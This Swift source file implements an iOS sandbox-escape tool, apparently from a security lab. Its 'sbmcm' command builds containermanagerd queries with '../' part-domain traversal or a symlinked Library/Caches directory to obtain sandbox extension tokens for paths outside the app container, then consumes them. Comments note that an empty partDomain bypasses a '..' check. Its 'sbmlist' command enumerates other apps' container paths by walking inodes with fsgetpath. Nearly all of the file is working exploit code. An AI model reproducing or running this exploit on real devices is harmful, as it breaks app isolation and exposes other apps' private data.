/**
 * [INPUT]: dlopen /usr/lib/system/libsystem_containermanager.dylib, libxpc and
 *          libSystem; call container_query_* and sandbox_extension_consume;
 *          FileManager.containerURL(forSecurityApplicationGroupIdentifier:).
 * [OUTPUT]: SandboxMCM.run(args:) — the `sbmcm` builtin (class-13 part-domain
 *           traversal, class-7 part-directory symlink, and `wqclean` restore);
 *           SandboxPaths.run(args:) — the `sbmlist` builtin. No other symbols.
 * [POS]: sandbox-escape lane. Independent of the kernel R/W command set. It
 *        drives the containermanagerd query path and reports the real
 *        sandbox_extension_consume outcome, with a control on the same path so
 *        a result is evidence and not a guess.
 */
import Darwin
import Foundation

// The container-query escape (bad_query / worse_query): a sandboxed app builds
// an MCM query whose part-domain (class 13) or part-directory symlink (class 7)
// resolves out of the queried container; containermanagerd then issues a
// sandbox extension for the resolved path. Consuming that token widens our own
// profile.
enum SandboxMCM {

    private typealias Fn0P       = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias FnP64      = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias FnPP       = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias FnPC       = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>?) -> Void
    private typealias FnPtoP     = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias FnPtoC     = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    private typealias FnVoidP    = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias FnCtoP     = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
    private typealias FnConsume  = @convention(c) (UnsafePointer<CChar>?) -> Int64
    private typealias FnRelease  = @convention(c) (Int64) -> Int32

    /// Resolved MCM / libxpc / libSystem entry points for one call.
    private struct Libs {
        let create: Fn0P
        let setClass: FnP64
        let setIdents: FnPP
        let setFlags: FnP64
        let setPart: FnP64
        let setPartDomain: FnPC?
        let getResult: FnPtoP
        let qfree: FnVoidP
        let copyToken: FnPtoC
        let xpcString: FnCtoP
        let xpcRelease: FnVoidP
        let consume: FnConsume
        let release: FnRelease?
    }

    private static func sym<T>(_ h: UnsafeMutableRawPointer, _ n: String, _ t: T.Type) -> T? {
        guard let s = dlsym(h, n) else { return nil }
        return unsafeBitCast(s, to: T.self)
    }

    private static func loadLibs() -> (Libs, [UnsafeMutableRawPointer])? {
        var handles: [UnsafeMutableRawPointer] = []
        guard let mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL)
        else { return nil }
        handles.append(mgr)
        guard let xpc = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW) else { return nil }
        handles.append(xpc)
        guard let sys = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else { return nil }
        handles.append(sys)
        guard let create = sym(mgr, "container_query_create", Fn0P.self),
              let setClass = sym(mgr, "container_query_set_class", FnP64.self),
              let setIdents = sym(mgr, "container_query_set_group_identifiers", FnPP.self),
              let setFlags = sym(mgr, "container_query_operation_set_flags", FnP64.self),
              let setPart = sym(mgr, "container_query_operation_set_part", FnP64.self),
              let getResult = sym(mgr, "container_query_get_single_result", FnPtoP.self),
              let qfree = sym(mgr, "container_query_free", FnVoidP.self),
              let copyToken = sym(mgr, "container_copy_sandbox_token", FnPtoC.self),
              let xpcString = sym(xpc, "xpc_string_create", FnCtoP.self),
              let xpcRelease = sym(xpc, "xpc_release", FnVoidP.self),
              let consume = sym(sys, "sandbox_extension_consume", FnConsume.self) else {
            for h in handles { dlclose(h) }
            return nil
        }
        let libs = Libs(create: create, setClass: setClass, setIdents: setIdents,
                        setFlags: setFlags, setPart: setPart,
                        setPartDomain: sym(mgr, "container_query_operation_set_part_domain", FnPC.self),
                        getResult: getResult, qfree: qfree, copyToken: copyToken,
                        xpcString: xpcString, xpcRelease: xpcRelease, consume: consume,
                        release: sym(sys, "sandbox_extension_release", FnRelease.self))
        return (libs, handles)
    }

    // Read up to `max` bytes of a path; nil on open failure.
    private static func peek(_ path: String, _ max: Int) -> [UInt8]? {
        let fd = open(path, O_RDONLY)
        if fd < 0 { return nil }
        defer { close(fd) }
        var buf = [UInt8](repeating: 0, count: max)
        let n = read(fd, &buf, max)
        if n < 0 { return nil }
        return Array(buf[0..<n])
    }

    private static func listDir(_ path: String, cap: Int = 40) -> (names: [String], err: Int32) {
        guard let d = opendir(path) else { return ([], errno) }
        defer { closedir(d) }
        var names: [String] = []
        while let e = readdir(d) {
            let n = withUnsafeBytes(of: e.pointee.d_name) { raw -> String in
                let p = raw.baseAddress!.assumingMemoryBound(to: CChar.self)
                return String(cString: p)
            }
            if n == "." || n == ".." { continue }
            names.append(n)
            if names.count >= cap { break }
        }
        return (names, 0)
    }

    /// One class-13 bad_query attempt. code: 0 ok; -4 token nil; -5 no result.
    private static func attempt13(
        _ l: Libs, target: String, depth: Int, part: UInt64, flags: UInt64, identifier: String
    ) -> (handle: Int64, code: Int, detail: String) {
        guard let q = l.create() else { return (-1, -3, "query-create-nil") }
        defer { l.qfree(q) }
        l.setClass(q, 13) // MCMSharedSystemDataContainer -> containermanagerd_system
        guard let idp = l.xpcString(identifier) else { return (-1, -6, "xpc-string-nil") }
        l.setIdents(q, idp)
        l.setPart(q, part) // part 3 = Library/Caches
        guard let spd = l.setPartDomain else {
            l.xpcRelease(idp); return (-1, -7, "set-part-domain-missing")
        }
        let partDomain = String(repeating: "../", count: depth) + target
        partDomain.withCString { spd(q, $0) }
        l.setFlags(q, flags)
        let r = queryBounded(l, q: q, seconds: 8)
        guard let res = r.result else {
            l.xpcRelease(idp); return (-1, r.blocked ? -8 : -5, r.blocked ? "getResult-BLOCKED" : "query-rejected(no-result)")
        }
        guard let tok = l.copyToken(res) else {
            l.xpcRelease(idp); return (-1, -4, "copy-token-nil")
        }
        let h = l.consume(UnsafePointer(tok))
        free(tok); l.xpcRelease(idp)
        return (h, 0, "ok")
    }

    /// getResult can block forever when containermanagerd wedges on a symlinked
    /// part directory. Run it on a background thread with a wall-clock bound so
    /// the command still reports. An abandoned call leaks the thread.
    private static func queryBounded(
        _ l: Libs, q: UnsafeMutableRawPointer, seconds: Int
    ) -> (result: UnsafeMutableRawPointer?, blocked: Bool) {
        var res: UnsafeMutableRawPointer? = nil
        let sem = DispatchSemaphore(value: 0)
        DispatchQueue.global(qos: .userInitiated).async {
            res = l.getResult(q)
            sem.signal()
        }
        if sem.wait(timeout: .now() + .seconds(seconds)) == .timedOut {
            return (nil, true)
        }
        return (res, false)
    }

    /// Observe the path after an extension is held or released.
    private static func observe(_ path: String, _ tag: String) -> String {
        var isDir: ObjCBool = false
        if FileManager.default.fileExists(atPath: path, isDirectory: &isDir), isDir.boolValue {
            let (names, lerr) = listDir(path)
            return "  \(tag) opendir → \(names.count) entries (err=\(lerr)): \(names.prefix(16).joined(separator: " "))\n"
        } else if let b = peek(path, 32) {
            let hex = b.map { String(format: "%02x", $0) }.joined()
            return "  \(tag) read \(b.count)B: \(hex.prefix(96))\n"
        }
        return "  \(tag) open DENIED errno=\(errno)\n"
    }

    // MARK: - class 7 worse_query (part-directory symlink)

    private static func cachesURL(group: String) -> URL? {
        guard let g = FileManager.default
            .containerURL(forSecurityApplicationGroupIdentifier: group) else { return nil }
        return g.appendingPathComponent("Library/Caches")
    }

    /// Restore <appGroup>/Library/Caches to an empty directory (undo a wq run).
    private static func runWQClean(_ args: [String]) -> String {
        let group = args.first.flatMap { $0.contains(".") ? $0 : nil } ?? "group.com.sptm-lab.sbx"
        guard let caches = cachesURL(group: group) else {
            return "sbmcm-wqclean: group '\(group)' container URL = nil\n"
        }
        let fm = FileManager.default
        try? fm.removeItem(at: caches)
        do { try fm.createDirectory(at: caches, withIntermediateDirectories: false) }
        catch { return "sbmcm-wqclean: recreate failed: \(error)\n" }
        var isDir: ObjCBool = false
        let ok = fm.fileExists(atPath: caches.path, isDirectory: &isDir) && isDir.boolValue
        return "sbmcm-wqclean: group='\(group)' caches=\(caches.path) isDir=\(ok)\n"
    }

    /// worse_query Strategy 2: replace <appGroup>/Library/Caches with a symlink
    /// to `target`, query MCM class 7 (part 3, empty partDomain), consume the
    /// token, then restore the directory.
    private static func runWorseQuery(_ args: [String]) -> String {
        var target = "/private/var/mobile"
        var group = "group.com.sptm-lab.sbx"
        var flags: UInt64 = 0x0000008100000000
        var dry = false
        for a in args {
            if a == "dry" { dry = true }
            else if a.hasPrefix("/") { target = a }
            else if let eq = a.firstIndex(of: "=") {
                let k = String(a[a.startIndex..<eq])
                let v = String(a[a.index(after: eq)...])
                if k == "group" { group = v }
                else if k == "flags" { flags = UInt64(v, radix: 16) ?? flags }
            }
        }
        var out = "sbmcm-wq: uid=\(getuid()) group=\(group)\(dry ? " [dry]" : "")\n  target=\(target)\n"
        guard let caches = cachesURL(group: group) else {
            let cf = open(target, O_RDONLY); let ce = cf < 0 ? errno : 0; if cf >= 0 { close(cf) }
            out += "  group container URL = nil (App Group absent from signed entitlements)\n"
            out += "  CONTROL open(target)=\(cf >= 0 ? "OK" : "DENIED errno=\(ce)")\n"
            return out
        }
        out += "  caches=\(caches.path)\n"
        let cf = open(target, O_RDONLY); let ce = cf < 0 ? errno : 0; if cf >= 0 { close(cf) }
        out += "  CONTROL open(target)=\(cf >= 0 ? "OK" : "DENIED errno=\(ce)")\n"

        guard let (l, handles) = loadLibs() else { return out + "  symbol resolution failed\n" }
        defer { for h in handles { dlclose(h) } }

        let fm = FileManager.default
        try? fm.removeItem(at: caches)
        do { try fm.createSymbolicLink(atPath: caches.path, withDestinationPath: target) }
        catch { return out + "  symlink create failed: \(error)\n" }
        out += "  symlink installed\n"

        if !dry {
            var handle: Int64 = -1
            if let q = l.create() {
                l.setClass(q, 7) // MCMSharedDataContainer -> containermanagerd
                if let idp = l.xpcString(group) {
                    l.setIdents(q, idp)
                    l.setPart(q, 3)
                    l.setPartDomain.map { $0(q, "") } // empty partDomain bypasses the 27.2 ".." check
                    l.setFlags(q, flags)
                    let r = queryBounded(l, q: q, seconds: 8)
                    if r.blocked {
                        out += "  getResult BLOCKED >8s (containermanagerd wedged on the symlink)\n"
                    } else if let res = r.result {
                        if let tok = l.copyToken(res) {
                            handle = l.consume(UnsafePointer(tok)); free(tok)
                            out += "  query accepted; token consumed handle=\(handle)\n"
                        } else { out += "  query returned a result but NO sandbox token\n" }
                    } else { out += "  query rejected (no result)\n" }
                    l.xpcRelease(idp)
                }
                l.qfree(q)
            }
            out += observe(target, "AFTER")
            if handle >= 0, let rel = l.release { _ = rel(handle) }
        }

        // Restore the group's Library/Caches whether or not the query ran.
        try? fm.removeItem(at: caches)
        try? fm.createDirectory(at: caches, withIntermediateDirectories: false)
        var isDir: ObjCBool = false
        let restored = fm.fileExists(atPath: caches.path, isDirectory: &isDir) && isDir.boolValue
        out += "  restored caches isDir=\(restored)\n"
        let cf2 = open(target, O_RDONLY); let ce2 = cf2 < 0 ? errno : 0; if cf2 >= 0 { close(cf2) }
        out += "  RELEASED recheck open(target)=\(cf2 >= 0 ? "OK" : "DENIED errno=\(ce2)")\n"
        return out
    }

    // MARK: - entry point

    static func run(args: [String]) -> String {
        if args.first == "wq" { return runWorseQuery(Array(args.dropFirst())) }
        if args.first == "wqclean" { return runWQClean(Array(args.dropFirst())) }

        var path = "/private/var/mobile/Containers/Data/Application"
        var depth = 8
        var flags: UInt64 = 0x0000008000000000
        var part: UInt64 = 3
        var doRelease = true
        var probeSweep = false
        var identifier = "systemgroup.com.apple.mobilegestaltcache"

        for a in args {
            if a == "probe" { probeSweep = true }
            else if a == "keep" { doRelease = false }
            else if a.hasPrefix("/") { path = a }
            else if let eq = a.firstIndex(of: "=") {
                let k = String(a[a.startIndex..<eq])
                let v = String(a[a.index(after: eq)...])
                switch k {
                case "depth": depth = Int(v) ?? depth
                case "flags": flags = UInt64(v, radix: 16) ?? flags
                case "part": part = UInt64(v) ?? part
                case "id": identifier = v
                default: break
                }
            }
        }

        guard let (l, handles) = loadLibs() else { return "sbmcm: symbol resolution failed\n" }
        defer { for h in handles { dlclose(h) } }

        var out = "sbmcm: uid=\(getuid()) resolved(pd=\(l.setPartDomain != nil))\n"
        out += "  path=\(path)\n"
        let cfd = open(path, O_RDONLY); let ctlErr = cfd < 0 ? errno : 0; if cfd >= 0 { close(cfd) }
        out += "  CONTROL open(path)=\(cfd >= 0 ? "OK" : "DENIED errno=\(ctlErr)")\n"

        if probeSweep {
            for d in 0...12 {
                let r = attempt13(l, target: path, depth: d, part: part, flags: flags, identifier: identifier)
                out += "  probe depth=\(d) handle=\(r.handle) code=\(r.code) \(r.detail)\n"
                if r.handle >= 0, let rel = l.release { _ = rel(r.handle) }
            }
            return out
        }

        let r = attempt13(l, target: path, depth: depth, part: part, flags: flags, identifier: identifier)
        out += String(format: "  attempt class=13 part=%llu depth=%d flags=0x%llx\n", part, depth, flags)
        out += "  result: handle=\(r.handle) code=\(r.code) \(r.detail)\n"
        if r.handle >= 0 {
            out += observe(path, "AFTER")
            if doRelease, let rel = l.release { _ = rel(r.handle) }
            let afd = open(path, O_RDONLY); let aerr = afd < 0 ? errno : 0; if afd >= 0 { close(afd) }
            out += "  RELEASED recheck open(path)=\(afd >= 0 ? "OK" : "DENIED errno=\(aerr)")\n"
        }
        return out
    }
}

// fsgetpath inode enumeration: recover container directory UUIDs without any
// sandbox extension, using only the caller's own volume fsid. Paths come back
// with an optional /private prefix; normalize both sides before comparing.
enum SandboxPaths {
    private static func norm(_ s: String) -> String {
        s.hasPrefix("/private/") ? String(s.dropFirst("/private".count)) : s
    }

    static func run(args: [String]) -> String {
        var prefix = "/var/mobile/Containers/Data/Application"
        var maxIno = 200000
        for a in args {
            if a.hasPrefix("/") { prefix = a }
            else if let n = Int(a) { maxIno = n }
        }
        let seed = NSHomeDirectory()
        var sfs = statfs()
        guard statfs(seed, &sfs) == 0 else {
            return "sbmlist: statfs seed failed errno=\(errno)\n"
        }
        let npre = norm(prefix)
        var out = "sbmlist: seed=\(seed) prefix=\(prefix) maxIno=\(maxIno)\n"
        var found: [String] = []
        var buf = [CChar](repeating: 0, count: 1200)
        for ino in 1...maxIno {
            let n = buf.withUnsafeMutableBufferPointer { bp -> Int in
                withUnsafeMutablePointer(to: &sfs.f_fsid) { fsidp in
                    fsgetpath(bp.baseAddress, bp.count, fsidp, UInt64(ino))
                }
            }
            if n <= 0 { continue }
            let p = norm(String(cString: buf))
            if p.hasPrefix(npre), p.count > npre.count,
               p[p.index(p.startIndex, offsetBy: npre.count)] == "/" {
                let rest = p.dropFirst(npre.count + 1)
                if !rest.contains("/") { found.append(p) }
            }
        }
        out += "  found \(found.count) entry(ies) under prefix:\n"
        for f in found.prefix(60) { out += "    \(f)\n" }
        return out
    }
}
